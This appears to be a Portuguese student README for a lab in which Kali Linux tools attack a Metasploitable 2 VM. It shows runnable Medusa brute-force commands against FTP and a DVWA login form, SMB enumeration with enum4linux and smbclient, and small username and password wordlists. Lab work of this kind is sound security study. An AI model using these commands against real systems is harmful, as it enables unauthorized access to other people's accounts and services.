# 🔐 Projeto de Testes de Segurança com Kali Linux, Medusa e Metasploitable 2

## 📌 Visão Geral

Neste projeto, realizei alguns testes de segurança em um ambiente controlado usando o Kali Linux como máquina atacante e o Metasploitable 2 como alvo vulnerável.

A proposta foi entender, na prática, como funcionam ataques de força bruta em diferentes serviços e o quanto sistemas mal configurados podem ser facilmente explorados.

---

##  Objetivos

* Simular ataques de força bruta
* Utilizar ferramentas como Medusa no Kali Linux
* Entender falhas de autenticação
* Praticar enumeração de serviços
* Documentar todo o processo de forma clara

---

##  Ambiente

O laboratório foi montado no VirtualBox com duas máquinas virtuais:

* Kali Linux (atacante)
* Metasploitable 2 (alvo)

As duas foram configuradas em rede interna (Host-Only), permitindo a comunicação entre elas.

---

## 🔍 Como foi feito

O fluxo seguido durante os testes foi:

1. Identificar serviços ativos
2. Coletar informações do alvo (enumeração)
3. Testar credenciais com brute force
4. Validar acessos encontrados
5. Analisar os riscos envolvidos

---

#  Ataque 1 — FTP Brute Force

##  Objetivo

Descobrir usuário e senha válidos no serviço FTP.

## 🧪 Comando utilizado

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp
```

## ✅ Resultado

Com uma wordlist simples, foi possível encontrar credenciais válidas. Isso mostra como serviços expostos e sem proteção contra múltiplas tentativas são vulneráveis.

---

#  Ataque 2 — DVWA (Login Web)

## 📌 Objetivo

Automatizar tentativas de login em um formulário web vulnerável.

## 🧪 Comando utilizado

```bash
medusa -h 192.168.xx.xxx -u admin -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m FAIL='Login failed'
```

##  Resultado

Foi possível identificar a senha correta do usuário `admin` utilizando brute force.
Durante os testes, também percebi que a ferramenta pode apresentar falsos positivos dependendo da resposta da aplicação, o que exige validação manual.

---

# 🖧 Ataque 3 — SMB (Enumeração + Testes)

## Objetivo

Coletar informações sobre usuários e verificar acessos via SMB.

## Enumeração

```bash
enum4linux -a 192.168.xx.xxx
```
  Teste de acesso

```bash
smbclient -L //192.168.xx.xxx -N
```

  Evidência



##  Resultado

Foi possível identificar usuários e compartilhamentos disponíveis. Essas informações podem ser utilizadas em ataques posteriores, como brute force ou password spraying.



#  Wordlists utilizadas

### Senhas (`pass.txt`)

```
123456
password
teste
```

### Usuários (`users.txt`)

```
admin
msfadmin
user
```


#  O que aprendi

Esse projeto ajudou bastante a entender:

* Como funciona brute force na prática
* Diferença entre tentativa e sucesso real
* Importância da enumeração antes do ataque
* Como documentar um teste técnico



#  Conclusão

Mesmo em um ambiente simples, já dá pra ver como falhas básicas podem comprometer um sistema.
Esse tipo de prática ajuda muito a enxergar a segurança não só do lado do ataque, mas também da defesa.



#  Autor

Taynara Sales

Taynara Sales
